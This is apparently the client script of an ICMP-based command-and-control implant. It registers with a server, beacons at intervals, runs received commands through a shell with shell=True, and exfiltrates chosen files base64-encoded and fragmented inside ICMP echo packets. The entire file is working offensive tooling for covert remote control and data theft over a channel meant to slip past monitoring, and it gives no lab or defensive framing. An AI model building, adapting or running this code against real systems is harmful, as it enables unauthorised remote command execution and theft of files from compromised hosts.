# === Imports ===
import os
from base64 import b64encode
from signal import SIGINT, signal
from subprocess import TimeoutExpired, run
from threading import Thread
from time import sleep, time
from typing import Optional

from config import (BEACON_INTERVAL, ICMP_ID_BASE, LISTEN_INTERFACE,
                    MAX_CHUNK_SIZE, SERVER_IP, TIMEOUT)
# === Own modules ===
from protocol import (Flags, ICMPSniffer, create_icmp_request, fragment_data,
                      get_packet_info, is_icmp_echo_reply, pack_data,
                      send_icmp_packet, unpack_data)


# === ICMPClient class ===
class ICMPClient:
    """ICMP-based C2 client: registers, beacons, executes commands, uploads files."""

    SLEEP_SLICE = 0.1  # small sleep granularity (seconds)

    def __init__(self) -> None:
        # Session & state
        self.session_id: int = 0
        self.running: bool = False
        self.in_transfer: bool = False

        # Networking
        self.server_ip: str = SERVER_IP
        self.sniffer = ICMPSniffer(filter_str=f"icmp and host {SERVER_IP}", interface=LISTEN_INTERFACE)

        # Registration/response handshakes
        self.waiting_for_response: bool = False
        self.response_received: bool = False

        # Register response handler
        self.sniffer.add_handler(self._handle_server_response)

    # ---------- registration ----------
    def register(self) -> bool:
        """Register with the server to obtain a session ID."""
        print(f"[+] Attempting to register with server at {self.server_ip}...")
        try:
            payload = pack_data(0, 0, Flags.REGISTRATION, "REGISTER")
            packet = create_icmp_request(self.server_ip, ICMP_ID_BASE, 0, payload)

            self._arm_wait_for_response()
            self._send_packet(packet)
            print("[+] Registration packet sent, waiting for response...")

            # Wait for registration response with timeout
            start = time()
            while self.waiting_for_response and (time() - start) < TIMEOUT:
                sleep(self.SLEEP_SLICE)

            if self.response_received:
                print(f"[+] Registration successful! Session ID: {self.session_id}")
                return True

            print("[-] Registration timeout - no response from server")
            return False

        except KeyboardInterrupt:
            print("\n[!] Registration interrupted by user")
            return False
        except Exception as e:
            print(f"[-] Registration failed: {e}")
            return False

    # ---------- sniffer callback ----------
    def _handle_server_response(self, packet) -> None:
        """Handle ICMP Echo Reply packets from server."""
        try:
            if not is_icmp_echo_reply(packet):
                return

            info = get_packet_info(packet)
            if not info or info["src_ip"] != self.server_ip:
                return

            proto = unpack_data(info["payload"])
            if not proto:
                return

            sid, _, flg, data = proto

            # Ignore kernel echoing our BEACON back if server is down
            if isinstance(data, (bytes, bytearray)) and data.startswith(b"BEACON"):
                return

            # Registration handshake
            if self.waiting_for_response and (flg & Flags.REGISTRATION):
                if isinstance(data, (bytes, bytearray)) and data.startswith(b"SESSION_ID:"):
                    try:
                        self.session_id = int(data.split(b":", 1)[1])
                        self.response_received = True
                    except Exception:
                        pass
                self.waiting_for_response = False
                return

            # Regular commands must target our session
            if sid != self.session_id:
                return

            cmd_str = data.decode("utf-8") if isinstance(data, (bytes, bytearray)) else str(data)

            if cmd_str == "HEARTBEAT":
                print("[+] Acknowledgment received" if self.in_transfer else "[+] Heartbeat received")
                return

            print(f"[+] Received command: {cmd_str}")
            Thread(target=self.handle_command, args=(cmd_str,), daemon=True).start()

        except Exception as e:
            print(f"[-] Error handling server response: {e}")

    # ---------- beacon loop ----------
    def beacon(self) -> None:
        """Periodic beacon: check in, receive commands, and keep-alive."""
        print(f"[+] Starting beacon loop (interval: {BEACON_INTERVAL}s)")
        self.running = True

        seq = 0
        while self.running:
            try:
                if not self.in_transfer:
                    payload = pack_data(self.session_id, 0, 0, "BEACON")
                    packet = create_icmp_request(self.server_ip, ICMP_ID_BASE, seq, payload)
                    self._send_packet(packet)
                    seq = (seq + 1) % 65536  # keep in valid range

                self._sleep_interruptibly(BEACON_INTERVAL)

            except KeyboardInterrupt:
                print("\n[!] Stopping beacon...")
                break
            except Exception as e:
                print(f"[-] Beacon error: {e}")
                self._sleep_interruptibly(BEACON_INTERVAL)

        self.stop()

    # ---------- command execution ----------
    def handle_command(self, cmd: str) -> None:
        """Execute a single command and send its output (or request file upload)."""
        try:
            if cmd.startswith("upload "):
                fp = cmd[7:].strip()
                self.send_file(fp)
                return

            print(f"[+] Executing: {cmd}")
            out = self.execute_command(cmd)
            self.send_output(out if out else "Command executed (no output)")

        except Exception as e:
            msg = f"Error executing command: {e}"
            print(f"[-] {msg}")
            self.send_output(msg)

    def execute_command(self, cmd: str) -> str:
        """Run shell command with timeout; return combined stdout/stderr."""
        try:
            res = run(cmd, shell=True, capture_output=True, text=True, timeout=30)
            out = (res.stdout or "")
            if res.stderr:
                out += f"\nSTDERR:\n{res.stderr}"
            return out.strip()
        except TimeoutExpired:
            return "Command timed out"
        except Exception as e:
            return f"Execution error: {e}"

    # ---------- file transfer ----------
    def send_file(self, fp: str) -> None:
        """Read a file, base64-encode, and send to server (fragmented)."""
        try:
            if not os.path.exists(fp):
                self.send_output(f"Error: File '{fp}' not found")
                return

            size = os.path.getsize(fp)
            print(f"[+] Sending file: {fp} ({size} bytes)")

            with open(fp, "rb") as f:
                data = f.read()

            b64 = b64encode(data).decode("ascii")
            name = os.path.basename(fp)
            header = f"FILE_TRANSFER:{name}:{size}:{b64}"

            self.send_output(header)

        except Exception as e:
            msg = f"Error sending file '{fp}': {e}"
            print(f"[-] {msg}")
            self.send_output(msg)

    # ---------- output / fragmentation ----------
    def send_output(self, out: str) -> None:
        """Fragment large output and send sequentially."""
        try:
            frags = fragment_data(out, MAX_CHUNK_SIZE)
            print(f"[+] Sending output in {len(frags)} fragments (max payload: {MAX_CHUNK_SIZE} bytes)")

            for seq_num, (chunk, is_last) in enumerate(frags):
                flg = Flags.END if is_last else 0
                self.in_transfer = True
                ok = self._send_fragment(seq_num, flg, chunk)
                if not ok:
                    print(f"[-] Failed to send fragment {seq_num}")
                    break
                if not is_last:
                    sleep(self.SLEEP_SLICE)

            self.in_transfer = False
            print("[+] Transmission complete")

        except Exception as e:
            print(f"[-] Error sending output: {e}")
            self.in_transfer = False

    # ---------- low-level senders / utils ----------
    def _send_fragment(self, seq_num: int, flags: int, data: str | bytes) -> bool:
        """Build and send a single fragment as ICMP Echo Request."""
        try:
            payload = pack_data(self.session_id, seq_num, flags, data)
            packet = create_icmp_request(self.server_ip, ICMP_ID_BASE, seq_num, payload)
            return self._send_packet(packet)
        except Exception as e:
            print(f"[-] Error sending fragment {seq_num}: {e}")
            return False

    def _send_packet(self, packet) -> bool:
        """Send a scapy packet using protocol helper."""
        try:
            send_icmp_packet(packet)
            return True
        except Exception as e:
            print(f"[-] Packet send error: {e}")
            return False

    def _arm_wait_for_response(self) -> None:
        """Enter waiting state for a single response."""
        self.waiting_for_response = True
        self.response_received = False

    def _sleep_interruptibly(self, total: float) -> None:
        """Sleep in small slices, honoring stop requests."""
        steps = int(max(total / self.SLEEP_SLICE, 1))
        for _ in range(steps):
            if not self.running:
                break
            sleep(self.SLEEP_SLICE)

    # ---------- shutdown ----------
    def stop(self) -> None:
        """Gracefully stop the client."""
        print("[!] Stopping client...")
        self.running = False
        self.sniffer.stop()


# ---------- signal / main ----------
client_instance: Optional[ICMPClient] = None


def signal_handler(signum, frame) -> None:
    """Handle Ctrl+C gracefully."""
    print("\n[!] Interrupt signal received...")
    if client_instance:
        client_instance.stop()
    exit(0)


def main() -> None:
    """Entrypoint: start sniffer, register, then beacon."""
    global client_instance
    print("=== ICMP Client ===")
    print("Note: This requires root privileges to send/receive raw ICMP packets\n")

    signal(SIGINT, signal_handler)

    client_instance = ICMPClient()

    print("[+] Starting background ICMP packet sniffer...")
    t = Thread(target=client_instance.sniffer.start_sniffing, daemon=True)
    t.start()
    sleep(1)  # give sniffer a moment to initialize

    if not client_instance.register():
        print("[-] Failed to register with server")
        return

    try:
        client_instance.beacon()
    except KeyboardInterrupt:
        print("\n[!] Client interrupted, shutting down...")
    except Exception as e:
        print(f"[-] Unexpected error: {e}")
    finally:
        if client_instance:
            client_instance.stop()
        print("[+] Client shutdown complete")


if __name__ == "__main__":
    # Root is required for raw packet operations
    if os.geteuid() != 0:
        print("[-] This script requires root privileges to send/receive raw ICMP packets")
        print("    Run with: sudo python3 client.py")
        exit(1)
    main()
